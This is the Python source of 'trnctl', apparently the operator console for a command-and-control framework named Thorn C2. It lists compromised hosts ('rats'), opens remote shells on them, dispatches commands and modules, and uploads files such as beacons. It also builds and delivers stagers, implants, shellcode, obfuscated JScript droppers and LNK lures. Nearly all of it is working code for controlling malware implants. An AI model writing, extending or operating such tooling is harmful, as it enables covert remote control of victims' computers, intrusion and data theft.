#!/usr/bin/env python3
"""
trnctl — Thorn C2 interactive console

Rats:
  rats                               List all rats
  use <# | rat_id>                   Set active rat context
  back                               Clear active rat context
  info                               Show active rat details
  kill [# | rat_id | all]            Send die to implant and delete rat record

Execution:
  shell                              Drop into interactive shell
  command "<cmd>" [-w] [-t <secs>]   Dispatch a single shell command
  run <# | module_id> [key=value]    Dispatch any module by # or ID
  sleep <ms>                         Update beacon sleep interval
  upload <local_path> <remote_path>  Push a file to the rat
  die                                Kill the implant

Tasks:
  tasks                              Task history for active rat
  output <task_id>                   Show full task output

Resources:
  modules [search]                   List available modules (sets # index)
  implants [search]                  List generated implants
  stagers [search]                   List generated stagers
  stations [search]                  List generated stations
  shellcode                          List shellcode files

Build:
  build                              Show build config + status
  build config                       Edit payload config (key / IV / URL / imp_id)
  build all                          Full pipeline: stager + implant + donut
  build stager                       Compile + patch stager only
  build implant                      Compile + patch + donut implant only
  build jscript                      Generate obfuscated JScript stager
  build lnk                          Generate LNK shortcut
  build zip                          Build everything, package into ZIP
  build deliver                      Push stager to active rat via PowerShell

Generate:
  generate                           List available generators
  generate <language>                Assemble implant from component snippets
  generate station <language>        Assemble station from component snippets

Reporting:
  log [--rat <id>] [--limit <n>]     Show activity log (newest first)
  report [filename]                  Export engagement report as markdown

System:
  config <url> <api_key>             Save connection settings
  reload                             Reload modules from disk
  exit / quit                        Exit the console
"""

import base64
import cmd
import json
import re
import shlex
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

try:
    import readline
    HAS_READLINE = True
except ImportError:
    HAS_READLINE = False

from urllib.parse import quote

# ── Builder (bab package) ──────────────────────────────────────────────────────
# Lives in builder/ alongside this file.  Import failures are non-fatal so the
# CLI still works without the Rust toolchain / build dependencies present.
_BUILDER_DIR = Path(__file__).parent / "builder"
if str(_BUILDER_DIR) not in sys.path:
    sys.path.insert(0, str(_BUILDER_DIR))
try:
    from bab.config import (
        load_config  as load_build_cfg,
        save_config  as save_build_cfg,
        show_config  as show_build_cfg,
        edit_config  as edit_build_cfg,
        DEFAULT_CONFIG as _BUILD_DEFAULTS,
    )
    from bab.build    import build_all, build_stager, build_implant
    from bab.jscript  import do_stager as jscript_stager
    from bab.lnk      import do_lnk
    from bab.zip      import embed_in_zip
    from bab.generate import generate_implant, generate_station, list_generators
    HAS_BUILDER = True
except ImportError as _bab_err:
    HAS_BUILDER  = False
    _bab_err_str = str(_bab_err)

try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    print("requests not found. Run: pip install requests")
    sys.exit(1)

VERSION     = "2.0.0"
CONFIG_PATH = Path.home() / ".thorn.json"
HISTORY_PATH = Path.home() / ".thorn_history"

# ── ANSI ──────────────────────────────────────────────────────────────────────

RESET  = "\033[0m"
BOLD   = "\033[1m"
RED    = "\033[38;5;196m"
GREEN  = "\033[38;5;82m"
YELLOW = "\033[38;5;220m"
CYAN   = "\033[38;5;117m"
BLUE   = "\033[38;5;69m"
PURPLE = "\033[38;5;141m"
ORANGE = "\033[38;5;214m"
GREY   = "\033[38;5;245m"

ANSI_RE = re.compile(r"\033\[[0-9;]*m")

def strip_ansi(s): return ANSI_RE.sub("", str(s))
def vlen(s):       return len(strip_ansi(s))
def bold(s):       return f"{BOLD}{s}{RESET}"
def green(s):      return f"{GREEN}{s}{RESET}"
def yellow(s):     return f"{YELLOW}{s}{RESET}"
def cyan(s):       return f"{CYAN}{s}{RESET}"
def grey(s):       return f"{GREY}{s}{RESET}"
def orange(s):     return f"{ORANGE}{s}{RESET}"

def ok(msg):   print(f"  {GREEN}✓{RESET}  {msg}")
def err(msg):  print(f"  {RED}✗{RESET}  {msg}")
def info(msg): print(f"  {CYAN}·{RESET}  {msg}")
def warn(msg): print(f"  {YELLOW}!{RESET}  {msg}")

# ── Config ────────────────────────────────────────────────────────────────────

def load_config():
    if not CONFIG_PATH.exists():
        return None
    try:
        return json.loads(CONFIG_PATH.read_text())
    except Exception:
        return None

def get_session():
    cfg = load_config()
    if not cfg:
        return None, None
    s = requests.Session()
    s.cookies.set("auth", cfg["api_key"])
    s.verify = True
    s.headers.update({"Accept": "application/json"})
    return s, cfg["url"].rstrip("/")

def rat_url(url, rat_id, *parts):
    """Build a rat-specific API URL with the rat_id safely percent-encoded."""
    encoded = quote(rat_id, safe="")
    path = "/".join(["", "api", "rats", encoded] + list(parts))
    return url + path

def check(resp):
    if resp.status_code == 401:
        err("Unauthorized — check your API key")
        return None
    if not resp.ok:
        err(f"HTTP {resp.status_code}: {resp.text[:200]}")
        return None
    return resp

# ── Time helpers ──────────────────────────────────────────────────────────────

def fmt_ts(ts_ms):
    if not ts_ms:
        return grey("—")
    return datetime.fromtimestamp(ts_ms / 1000).strftime("%Y-%m-%d %H:%M:%S")

def time_ago(ts_ms):
    if not ts_ms:
        return grey("—")
    secs = (datetime.now().timestamp() * 1000 - ts_ms) / 1000
    if secs <  60:   return green(f"{int(secs)}s ago")
    if secs < 3600:  return green(f"{int(secs/60)}m ago")
    if secs < 86400: return yellow(f"{int(secs/3600)}h ago")
    return grey(f"{int(secs/86400)}d ago")

def rat_status(last_seen_ms):
    if not last_seen_ms:
        return grey("● unknown")
    secs = (datetime.now().timestamp() * 1000 - last_seen_ms) / 1000
    if secs <  300:  return green("● active")
    if secs < 3600:  return yellow("◌ idle")
    return grey("○ stale")

def task_status(t):
    if t.get("completed_at", 0): return green("✓ done")
    if t.get("retrieved_at", 0): return yellow("⟳ running")
    return cyan("· pending")

# ── Table renderer ────────────────────────────────────────────────────────────

def pad(cell, width):
    return cell + " " * max(0, width - vlen(cell))

def table(rows, headers, *, max_col=60, title=None):
    if not rows:
        print(f"  {grey('(none)')}\n")
        return

    col_w = [vlen(h) for h in headers]
    str_rows = [[str(c) for c in row] for row in rows]

    for row in str_rows:
        for i, cell in enumerate(row):
            col_w[i] = min(max_col, max(col_w[i], vlen(cell)))

    sep = "  " + "  ".join("─" * w for w in col_w)
    hdr = "  " + "  ".join(pad(bold(cyan(h)), col_w[i]) for i, h in enumerate(headers))

    if title:
        print(f"\n  {bold(title)}")
    print(hdr)
    print(sep)
    for row in str_rows:
        cells = []
        for i, cell in enumerate(row):
            raw = strip_ansi(cell)
            if len(raw) > max_col:
                cell = cell[:max_col - 1] + grey("…")
            cells.append(pad(cell, col_w[i]))
        print("  " + "  ".join(cells))
    print()

def print_output(output):
    if not output:
        print(f"\n  {grey('(no output)')}\n")
        return
    print(f"\n  {bold('Output:')}")
    print(f"  {'─' * 60}")
    for line in str(output).splitlines():
        print(f"  {line}")
    print()

# ── Banner ────────────────────────────────────────────────────────────────────

BANNER = f"""
{RED} ,--.--------. ,--.-,,-,--,   _,.---._                .-._        {RESET}
{RED}/==/,  -   , -Y==/  /|=|  | ,-.' , -  `.   .-.,.---. /==/ \\  .-._  {RESET}
{RED}\\==\\.-.  - ,-./==|_ ||=|, |/==/_,  ,  - \\ /==/  `   \\|==|, \\/ /, / {RESET}
{RED} `--`\\==\\- \\  |==| ,|/=| _|==|   .=.     |==|-, .=., |==|-  \\|  |  {RESET}
{RED}      \\==\\_ \\ |==|- `-' _ |==|_ : ;=:  - |==|   '='  /==| ,  | -|  {RESET}
{RED}      |==|- | |==|  _     |==| , '='     |==|- ,   .'|==| -   _ |  {RESET}
{RED}      |==|, | |==|   .-. ,\\\\==\\ -    ,_ /|==|_  . ,'.|==|  /\\ , |  {RESET}
{RED}      /==/ -/ /==/, //=/  | '.='. -   .' /==/  /\\ ,  )==/, | |- |  {RESET}
{RED}      `--`--` `--`-' `-`--`   `--`--''   `--`-`--`--'`--`./  `--`{RESET}

  {grey(f'v{VERSION}')}  {grey('·')}  {grey('Thorn C2 Console')}  {grey('·')}  {grey("type 'help' for commands")}
"""

# ── Rat monitor ───────────────────────────────────────────────────────────────

class RatMonitor:
    """Background thread: polls for new rat check-ins and notifies the operator."""
    INTERVAL = 10  # seconds between polls

    def __init__(self, console):
        self._console = console
        self._known   = set()
        self._first   = True
        self._running = False
        self._thread  = None

    def start(self):
        self._running = True
        self._thread  = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def stop(self):
        self._running = False

    def _loop(self):
        while self._running:
            try:
                self._poll()
            except Exception:
                pass
            # sleep in small increments so stop() is responsive
            for _ in range(self.INTERVAL * 10):
                if not self._running:
                    return
                time.sleep(0.1)

    def _poll(self):
        s, url = get_session()
        if not s:
            return
        try:
            resp = s.get(f"{url}/api/rats", timeout=5)
        except Exception:
            return
        if not resp.ok:
            return
        rats    = resp.json()
        current = {r["id"] for r in rats}
        new     = current - self._known
        if not self._first and new:
            for rat_id in sorted(new):
                self._notify(rat_id)
            self._console.rat_cache = [r["id"] for r in rats]
        self._known = current
        self._first = False

    def _notify(self, rat_id):
        short = rat_id[:24] + "…" if len(rat_id) > 24 else rat_id
        msg   = f"\n  {GREEN}◆{RESET}  {bold('New rat checked in')}  {cyan(short)}\n"
        if HAS_READLINE:
            buf = readline.get_line_buffer()
            sys.stdout.write(f"\r\033[K{msg}")
            sys.stdout.write(self._console.prompt + buf)
        else:
            sys.stdout.write(msg)
        sys.stdout.flush()


# ── Console ───────────────────────────────────────────────────────────────────

class ThornConsole(cmd.Cmd):

    def __init__(self):
        super().__init__()
        self.active_rat   = None   # full rat_id string
        self.rat_cache    = []     # cached rat list for tab completion
        self.module_cache = []     # cached module list for # indexing
        self._monitor    = RatMonitor(self)
        self._update_prompt()

        if HAS_READLINE:
            readline.set_completer_delims(" \t")
            readline.parse_and_bind("tab: complete")
            if HISTORY_PATH.exists():
                try:
                    readline.read_history_file(str(HISTORY_PATH))
                except Exception:
                    pass

    def _update_prompt(self):
        if self.active_rat:
            short = self.active_rat[:20] + ("…" if len(self.active_rat) > 20 else "")
            self.prompt = f"\n  {CYAN}thorn{RESET} {GREY}[{RESET}{GREEN}{short}{RESET}{GREY}]{RESET} {BOLD}»{RESET} "
        else:
            self.prompt = f"\n  {CYAN}thorn{RESET} {BOLD}»{RESET} "

    def _session(self):
        s, url = get_session()
        if not s:
            err("No config. Run: config <url> <api_key>")
        return s, url

    def _need_rat(self):
        if not self.active_rat:
            err("No active rat. Run: use <rat_id>")
            return False
        return True

    def cmdloop(self, intro=None):
        print(BANNER)
        cfg = load_config()
        if cfg:
            info(f"Connected to  {cyan(cfg['url'])}")
        else:
            warn("Not configured — run: config <url> <api_key>")
        print()
        self._monitor.start()
        try:
            super().cmdloop(intro="")
        finally:
            self._monitor.stop()
            if HAS_READLINE:
                try:
                    readline.write_history_file(str(HISTORY_PATH))
                except Exception:
                    pass

    def emptyline(self):
        pass

    def default(self, line):
        err(f"Unknown command: {line.split()[0]}  (type 'help')")

    # ── config ────────────────────────────────────────────────────────────────

    def do_config(self, arg):
        """config <url> <api_key>  —  Save connection config"""
        parts = arg.split()
        if len(parts) != 2:
            err("Usage: config <url> <api_key>")
            return
        url, api_key = parts
        data = {"url": url, "api_key": api_key}
        CONFIG_PATH.write_text(json.dumps(data, indent=2))
        ok(f"Config saved  →  {CONFIG_PATH}")
        info(f"URL:     {url}")
        info(f"API key: {api_key[:4]}{'*' * max(0, len(api_key) - 4)}")

    # ── rats ──────────────────────────────────────────────────────────────────

    def do_rats(self, arg):
        """rats  —  List all rats"""
        s, url = self._session()
        if not s: return
        resp = check(s.get(f"{url}/api/rats"))
        if not resp: return
        rats = resp.json()
        self.rat_cache = [r["id"] for r in rats]
        if not rats:
            info("No rats registered yet.")
            return
        rows = []
        for i, r in enumerate(rats):
            rid = r["id"]
            short_id = cyan(rid[:24]) + grey("…") if len(rid) > 24 else cyan(rid)
            rows.append([
                grey(str(i)),
                short_id,
                r.get("user",   grey("?")),
                r.get("host",   grey("?")),
                r.get("domain", grey("?")),
                time_ago(r.get("last_seen")),
                rat_status(r.get("last_seen")),
            ])
        table(rows, ["#", "RAT ID", "User", "Host", "Domain", "Last Seen", "Status"],
              title=f"Rats  {grey(f'({len(rats)} total)')}",
              max_col=28)

    # ── use ───────────────────────────────────────────────────────────────────

    def do_use(self, arg):
        """use <#|rat_id>  —  Set active rat context (use index from 'rats' or full id)"""
        rat_id = arg.strip()
        if not rat_id:
            err("Usage: use <#|rat_id>")
            return
        if rat_id.isdigit():
            idx = int(rat_id)
            if idx >= len(self.rat_cache):
                err(f"Index {idx} out of range — run 'rats' to refresh")
                return
            rat_id = self.rat_cache[idx]
        self.active_rat = rat_id
        self._update_prompt()
        ok(f"Active rat set  →  {cyan(rat_id)}")

    def complete_use(self, text, line, begidx, endidx):
        return [r for r in self.rat_cache if r.startswith(text)]

    # ── kill ──────────────────────────────────────────────────────────────────

    def do_kill(self, arg):
        """kill [# | rat_id | all]  —  Send die to implant then delete rat record"""
        s, url = self._session()
        if not s: return

        if arg.strip().lower() == "all":
            resp = check(s.get(f"{url}/api/rats"))
            if not resp: return
            rats = resp.json()
            if not rats:
                info("No rats to kill.")
                return
            module_id = self._find_module_by_type(s, url, "implant_control", title="Die")
            if not module_id:
                warn("Die module not found — deleting rat records only")
            for r in rats:
                rid = r["id"]
                if module_id:
                    self._dispatch_task(s, url, module_id, {}, wait=False, rat_id=rid)
                check(s.delete(rat_url(url, rid)))
            self.active_rat = None
            self._update_prompt()
            self.rat_cache = []
            ok(f"Killed {len(rats)} rat{'s' if len(rats) != 1 else ''}")
            return

        rat_id = arg.strip()
        if rat_id.isdigit():
            idx = int(rat_id)
            if not self.rat_cache:
                err("Rat cache empty — run 'rats' first")
                return
            if idx >= len(self.rat_cache):
                err(f"Index {idx} out of range — run 'rats' to refresh")
                return
            rat_id = self.rat_cache[idx]
        elif not rat_id:
            if not self._need_rat(): return
            rat_id = self.active_rat

        module_id = self._find_module_by_type(s, url, "implant_control", title="Die")
        if module_id:
            self._dispatch_task(s, url, module_id, {}, wait=False, rat_id=rat_id)
            info(f"Die sent to  {cyan(rat_id[:24])}")
        else:
            warn("Die module not found — deleting rat record only")

        resp = check(s.delete(rat_url(url, rat_id)))
        if not resp: return
        ok(f"Killed  {cyan(rat_id[:24])}")
        if self.active_rat == rat_id:
            self.active_rat = None
            self._update_prompt()
        if rat_id in self.rat_cache:
            self.rat_cache.remove(rat_id)

    # ── back ──────────────────────────────────────────────────────────────────

    def do_back(self, arg):
        """back  —  Clear active rat context"""
        if self.active_rat:
            ok(f"Cleared  {cyan(self.active_rat)}")
        self.active_rat = None
        self._update_prompt()

    # ── info ──────────────────────────────────────────────────────────────────

    def do_info(self, arg):
        """info  —  Show active rat details"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return

        resp = check(s.get(rat_url(url, self.active_rat, "info")))
        if not resp: return
        r = resp.json()

        print(f"\n  {bold('RAT')}  {cyan(self.active_rat)}")
        print(f"  {'─' * 55}")
        for k, v in [
            ("User",       r.get("user",      grey("?"))),
            ("Host",       r.get("host",      grey("?"))),
            ("Domain",     r.get("domain",    grey("?"))),
            ("Task type",  r.get("task_type", grey("?"))),
            ("First seen", fmt_ts(r.get("first_seen"))),
            ("Last seen",  fmt_ts(r.get("last_seen"))),
            ("Status",     rat_status(r.get("last_seen"))),
        ]:
            print(f"  {grey(k+':'):<24} {v}")
        print()

    # ── shell helpers ──────────────────────────────────────────────────────────

    def _find_shell_module(self, s, url):
        """Return the first os_shell module id, or None."""
        resp = check(s.get(f"{url}/api/search/modules",
                           params={"task_type": "os_shell", "title": "Shell Command"}))
        if not resp: return None
        mods = resp.json()
        if not mods:
            resp = check(s.get(f"{url}/api/search/modules",
                               params={"task_type": "os_shell"}))
            if not resp: return None
            mods = resp.json()
        if not mods:
            err("No os_shell module found. Try: reload")
            return None
        return mods[0]["id"]

    def _find_module_by_type(self, s, url, task_type, title=None):
        """Look up a module ID from the API by task_type and optional title."""
        params = {"task_type": task_type}
        if title:
            params["title"] = title
        resp = check(s.get(f"{url}/api/search/modules", params=params))
        if not resp: return None
        mods = resp.json()
        if not mods:
            err(f"No '{task_type}' module found — run 'reload' if recently added")
            return None
        return mods[0]["id"]

    def _resolve_module(self, ref):
        """Return a module dict from cache by # index or module ID."""
        ref = ref.strip()
        if ref.isdigit():
            idx = int(ref)
            if not self.module_cache:
                err("Module cache empty — run 'modules' first")
                return None
            if idx >= len(self.module_cache):
                err(f"Index {idx} out of range — run 'modules' to refresh")
                return None
            return self.module_cache[idx]
        m = next((m for m in self.module_cache if m["id"] == ref), None)
        if not m:
            err(f"Module '{ref}' not found — run 'modules' to refresh")
        return m

    def _dispatch_task(self, s, url, module_id, parameters, wait=True, timeout=60, rat_id=None):
        """Dispatch any module task to a rat (defaults to active rat).
        Returns (task_id, output) — output is None if not waiting or timed out."""
        target = rat_id or self.active_rat
        body = {"module_id": module_id, "parameters": parameters}
        resp = check(s.post(rat_url(url, target, "add_task"),
                            json=body,
                            headers={"Content-Type": "application/json"}))
        if not resp: return None, None
        task_id = resp.json().get("id", "?")
        if not wait:
            return task_id, None
        start = time.time()
        while time.time() - start < timeout:
            time.sleep(2)
            r2 = check(s.get(rat_url(url, target, "tasks")))
            if not r2: return task_id, None
            t = next((x for x in r2.json() if x["id"] == task_id), None)
            if t and t.get("completed_at", 0):
                return task_id, t.get("output", "")
        return task_id, None

    def _dispatch_and_wait(self, s, url, module_id, command, timeout=60):
        """Dispatch a shell command and block until output arrives. Returns output string or None."""
        _, output = self._dispatch_task(s, url, module_id, {"command": command}, timeout=timeout)
        return output

    def _shell_prompt(self):
        """Decode rat_id to produce a realistic shell prompt."""
        try:
            decoded = base64.b64decode(self.active_rat).decode(errors="replace")
            parts   = decoded.split(":")
            # format: rand5:imp_id:username:hostname:domain
            user = parts[2] if len(parts) > 2 else "user"
            host = parts[3] if len(parts) > 3 else "host"
            return f"{GREEN}{user}{RESET}@{CYAN}{host}{RESET} {BOLD}${RESET} "
        except Exception:
            return f"{CYAN}shell{RESET} {BOLD}${RESET} "

    # ── shell (interactive) ────────────────────────────────────────────────────

    def do_shell(self, arg):
        """shell  —  Drop into an interactive shell session on active rat"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return

        module_id = self._find_shell_module(s, url)
        if not module_id: return

        prompt = self._shell_prompt()
        info(f"Interactive shell — type {grey('exit')} to return to rizzcli\n")

        while True:
            try:
                command = input(f"  {prompt}").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break

            if not command:
                continue
            if command.lower() in ("exit", "quit", "back"):
                break

            output = self._dispatch_and_wait(s, url, module_id, command)
            if output is None:
                warn("No response — shell may have died or timed out")
                break
            if output:
                print()
                for line in output.splitlines():
                    print(f"    {line}")
                print()

        info("Returned to rizzcli")

    # ── command ────────────────────────────────────────────────────────────────

    def do_command(self, arg):
        """command "<cmd>" [-w] [-t <secs>]  —  Run a single shell command on active rat"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return

        # Parse --wait / -w and --timeout / -t
        wait    = False
        timeout = 60
        parts   = arg.split()
        cmd_parts = []
        i = 0
        while i < len(parts):
            if parts[i] in ("-w", "--wait"):
                wait = True
            elif parts[i] in ("-t", "--timeout") and i + 1 < len(parts):
                try:
                    timeout = int(parts[i + 1])
                    i += 1
                except ValueError:
                    pass
            else:
                cmd_parts.append(parts[i])
            i += 1

        command = " ".join(cmd_parts).strip('"\'')
        if not command:
            err("Usage: command \"<command>\"  [-w to wait for output]")
            return

        module_id = self._find_shell_module(s, url)
        if not module_id: return

        body = {"module_id": module_id, "parameters": {"command": command}}
        resp = check(s.post(rat_url(url, self.active_rat, "add_task"),
                            json=body,
                            headers={"Content-Type": "application/json"}))
        if not resp: return
        task_id = resp.json().get("id", "?")
        ok(f"Task scheduled  {cyan(task_id)}")
        info(f"Command: {command}")

        if not wait:
            info(f"Run  {grey(f'output {task_id}')}  when complete")
            return

        info("Waiting for output…")
        start = time.time()
        while time.time() - start < timeout:
            time.sleep(3)
            r2 = check(s.get(rat_url(url, self.active_rat, "tasks")))
            if not r2: return
            t = next((x for x in r2.json() if x["id"] == task_id), None)
            if t and t.get("completed_at", 0):
                ok(f"Completed in {int(time.time() - start)}s")
                print_output(t.get("output", ""))
                return

        warn(f"Timed out after {timeout}s — run:  output {task_id}")

    # ── tasks ─────────────────────────────────────────────────────────────────

    def do_tasks(self, arg):
        """tasks  —  Task history for active rat"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return
        resp = check(s.get(rat_url(url, self.active_rat, "tasks")))
        if not resp: return
        tasks = sorted(resp.json(),
                       key=lambda t: t.get("scheduled_at", 0), reverse=True)
        if not tasks:
            info("No tasks yet.")
            return
        rows = []
        for t in tasks:
            display = t.get("display") or t.get("module_id") or grey("?")
            preview = ""
            if t.get("output"):
                raw = str(t["output"]).strip().replace("\n", " ")
                preview = raw[:50] + ("…" if len(raw) > 50 else "")
            rows.append([cyan(t["id"]), display, fmt_ts(t.get("scheduled_at")),
                         task_status(t), preview])
        table(rows, ["Task ID", "Description", "Scheduled", "Status", "Output Preview"],
              title=f"Tasks  {grey(f'({len(tasks)} total)')}")

    # ── output ────────────────────────────────────────────────────────────────

    def do_output(self, arg):
        """output <task_id>  —  Show full output of a task"""
        task_id = arg.strip()
        if not task_id:
            err("Usage: output <task_id>")
            return
        s, url = self._session()
        if not s: return

        # Use active rat if set, otherwise scan all
        if self.active_rat:
            resp = check(s.get(rat_url(url, self.active_rat, "tasks")))
            if not resp: return
            tasks = resp.json()
        else:
            resp = check(s.get(f"{url}/api/rats"))
            if not resp: return
            tasks = []
            for r in resp.json():
                r2 = check(s.get(rat_url(url, r["id"], "tasks")))
                if r2:
                    tasks.extend(r2.json())

        t = next((x for x in tasks if x["id"] == task_id), None)
        if not t:
            err(f"Task '{task_id}' not found")
            return

        display = t.get("display") or t.get("module_id") or "?"
        print(f"\n  {bold('Task')}  {cyan(t['id'])}")
        print(f"  {'─' * 55}")
        for k, v in [
            ("Description", display),
            ("Status",      task_status(t)),
            ("Scheduled",   fmt_ts(t.get("scheduled_at"))),
            ("Retrieved",   fmt_ts(t.get("retrieved_at"))),
            ("Completed",   fmt_ts(t.get("completed_at"))),
        ]:
            print(f"  {grey(k+':'):<24} {v}")
        print_output(t.get("output"))

    # ── modules ───────────────────────────────────────────────────────────────

    def do_modules(self, arg):
        """modules [search]  —  List available modules"""
        s, url = self._session()
        if not s: return
        params = {}
        parts = arg.strip().split(None, 1)
        if parts:
            params["title"] = parts[0]
        resp = check(s.get(f"{url}/api/search/modules", params=params))
        if not resp: return
        mods = resp.json()
        if not mods:
            info("No modules found.")
            return
        self.module_cache = mods
        rows = [[grey(str(i)), cyan(m["id"]), m.get("task_type", grey("?")),
                 m.get("title", grey("?")), (m.get("description") or "")[:50]]
                for i, m in enumerate(mods)]
        table(rows, ["#", "ID", "Type", "Title", "Description"],
              title=f"Modules  {grey(f'({len(mods)} loaded)')}")

    # ── run ───────────────────────────────────────────────────────────────────

    def do_run(self, arg):
        """run <#|module_id> [key=value ...]  —  Dispatch any module to active rat"""
        if not self._need_rat(): return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            err(f"Parse error: {e}")
            return
        if not parts:
            err("Usage: run <#|module_id> [key=value ...]")
            return
        m = self._resolve_module(parts[0])
        if not m: return
        s, url = self._session()
        if not s: return
        params = {}
        for p in parts[1:]:
            if '=' in p:
                k, v = p.split('=', 1)
                params[k.strip()] = v.strip()
            else:
                err(f"Invalid parameter '{p}' — expected key=value")
                return
        info(f"Dispatching  {cyan(m.get('title', m['id']))}  …")
        task_id, output = self._dispatch_task(s, url, m["id"], params)
        if task_id is None: return
        if output is not None:
            ok("Completed")
            print_output(output)
        else:
            warn(f"No response — run:  output {task_id}")

    # ── sleep ─────────────────────────────────────────────────────────────────

    def do_sleep(self, arg):
        """sleep <ms>  —  Update beacon sleep interval on active rat"""
        if not self._need_rat(): return
        interval = arg.strip()
        if not interval or not interval.isdigit():
            err("Usage: sleep <milliseconds>  (e.g. sleep 30000)")
            return
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "implant_control", title="Sleep Config")
        if not module_id: return
        info(f"Setting sleep interval to {cyan(interval)}ms …")
        task_id, output = self._dispatch_task(s, url, module_id, {"interval": interval})
        if task_id is None: return
        if output is not None:
            ok(output)
        else:
            warn(f"No response — run:  output {task_id}")

    # ── die ───────────────────────────────────────────────────────────────────

    def do_die(self, arg):
        """die  —  Instruct active rat to exit cleanly"""
        if not self._need_rat(): return
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "implant_control", title="Die")
        if not module_id: return
        warn(f"Sending die to  {cyan(self.active_rat[:20])}  — implant will not respond")
        task_id, _ = self._dispatch_task(s, url, module_id, {}, wait=False)
        if task_id:
            ok(f"Die task queued  ({grey(task_id)})")

    # ── upload ────────────────────────────────────────────────────────────────

    def do_upload(self, arg):
        """upload <local_path> <remote_path>  —  Push a file from C2 to active rat"""
        if not self._need_rat(): return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            err(f"Parse error: {e}")
            return
        if len(parts) != 2:
            err('Usage: upload <local_path> <remote_path>')
            err('       upload /tmp/beacon.exe "C:\\Users\\Public\\beacon.exe"')
            return
        local_path, remote_path = parts
        if not Path(local_path).exists():
            err(f"Local file not found: {local_path}")
            return
        s, url = self._session()
        if not s: return
        module_id = self._find_module_by_type(s, url, "upload", title="Upload")
        if not module_id: return
        size = Path(local_path).stat().st_size
        info(f"Uploading  {cyan(local_path)}  ({size:,} bytes)  →  {cyan(remote_path)}  …")
        task_id, output = self._dispatch_task(
            s, url, module_id,
            {"local_path": local_path, "remote_path": remote_path},
            timeout=120)
        if task_id is None: return
        if output is not None:
            ok(output)
        else:
            warn(f"No response — run:  output {task_id}")

    # ── generate ──────────────────────────────────────────────────────────────

    def do_generate(self, arg):
        """generate [implant|station] [language]  —  Assemble a payload from component snippets"""
        if not self._build_guard(): return
        parts = arg.strip().lower().split()
        generators = list_generators()

        if not parts:
            print(f"\n  {bold('Available generators:')}")
            for lang, types in generators.items():
                print(f"    {cyan(lang.lower()):<16}  {grey('  ·  '.join(types))}")
            print(f"\n  {grey('generate <language>'):<38}  build implant")
            print(f"  {grey('generate station <language>'):<38}  build station")
            print()
            return

        # Detect optional "implant" / "station" prefix
        artifact = "implant"
        if parts[0] in ("implant", "station"):
            artifact = parts[0]
            parts = parts[1:]

        if not parts:
            print(f"\n  {bold(f'Available {artifact} generators:')}")
            for lang, types in generators.items():
                if artifact in types:
                    print(f"    {cyan(lang.lower())}")
            print()
            return

        lang_input = parts[0]
        match = next((l for l in generators if l.lower().startswith(lang_input)), None)
        if not match:
            err(f"Unknown language: {lang_input}")
            info("Available: " + "  ".join(l.lower() for l in generators))
            return

        if artifact not in generators.get(match, []):
            err(f"No {artifact} components available for {match}")
            return

        cfg = self._build_cfg()
        if artifact == "station":
            generate_station(match, cfg)
        else:
            generate_implant(match, cfg)

    # ── implants / stagers / stations (local backdoors/ listings) ────────────

    def _list_backdoor_dir(self, subdir: str, title: str, search: str = ""):
        """List files under backdoors/<subdir>/."""
        d = _BUILDER_DIR.parent / "backdoors" / subdir
        if not d.exists() or not any(d.iterdir()):
            info(f"No {title.lower()} found in backdoors/{subdir}/")
            return
        files = sorted(
            (f for f in d.iterdir() if f.is_file() and (not search or search in f.name)),
            key=lambda f: f.stat().st_mtime, reverse=True,
        )
        if not files:
            info(f"No {title.lower()} matching '{search}'")
            return
        rows = [[cyan(f.name), f"{f.stat().st_size:,} bytes", fmt_ts(f.stat().st_mtime * 1000)]
                for f in files]
        table(rows, ["Filename", "Size", "Generated"],
              title=f"{title}  {grey(f'({len(files)} files)')}")

    def do_implants(self, arg):
        """implants [search]  —  List generated implants"""
        self._list_backdoor_dir("implants", "Implants", arg.strip())

    def do_stagers(self, arg):
        """stagers [search]  —  List generated stagers"""
        self._list_backdoor_dir("stagers", "Stagers", arg.strip())

    def do_stations(self, arg):
        """stations [search]  —  List generated stations"""
        self._list_backdoor_dir("stations", "Stations", arg.strip())

    # ── shellcode ─────────────────────────────────────────────────────────────

    def do_shellcode(self, arg):
        """shellcode  —  List built shellcode files"""
        sc_dir = _BUILDER_DIR.parent / "backdoors" / "implant"
        if not sc_dir.exists() or not any(sc_dir.iterdir()):
            info("No shellcode found in backdoors/implant/")
            return
        files = sorted((f for f in sc_dir.iterdir() if f.is_file()),
                       key=lambda f: f.stat().st_mtime, reverse=True)
        if not files:
            info("No shellcode files in backdoors/implant/")
            return
        cfg = load_config()
        base = cfg["url"].rstrip("/") if cfg else ""
        rows = [[cyan(f.name), f"{f.stat().st_size:,} bytes",
                 fmt_ts(f.stat().st_mtime * 1000),
                 grey(f"{base}/shellcode/{f.name}")] for f in files]
        table(rows, ["Filename", "Size", "Modified", "URL"],
              title="Shellcode files")

    # ── reload ────────────────────────────────────────────────────────────────

    def do_reload(self, arg):
        """reload  —  Reload modules from disk"""
        s, url = self._session()
        if not s: return
        resp = check(s.put(f"{url}/api/reload_modules"))
        if resp:
            ok("Modules reloaded from disk.")

    # ── users ─────────────────────────────────────────────────────────────────

    def do_users(self, arg):
        """users  —  List all operator accounts and their implant access"""
        s, url = self._session()
        if not s: return
        resp = check(s.get(f"{url}/api/users"))
        if not resp: return
        users = resp.json()
        if not users:
            info("No operator accounts yet. Use: useradd <username>")
            return
        rows = [
            [cyan(u['username']), ', '.join(u.get('imp_ids', [])) or grey('none')]
            for u in users
        ]
        table(rows, ["Username", "Implant IDs"], title=f"Operators  {grey(f'({len(users)})')}")

    def do_useradd(self, arg):
        """useradd <username>  —  Create a new operator account and print their API key"""
        username = arg.strip()
        if not username:
            err("Usage: useradd <username>")
            return
        s, url = self._session()
        if not s: return
        resp = check(s.post(f"{url}/api/users", json={"username": username}))
        if not resp: return
        data = resp.json()
        if 'error' in data:
            err(data['error'])
            return
        ok(f"Operator created: {cyan(data['username'])}")
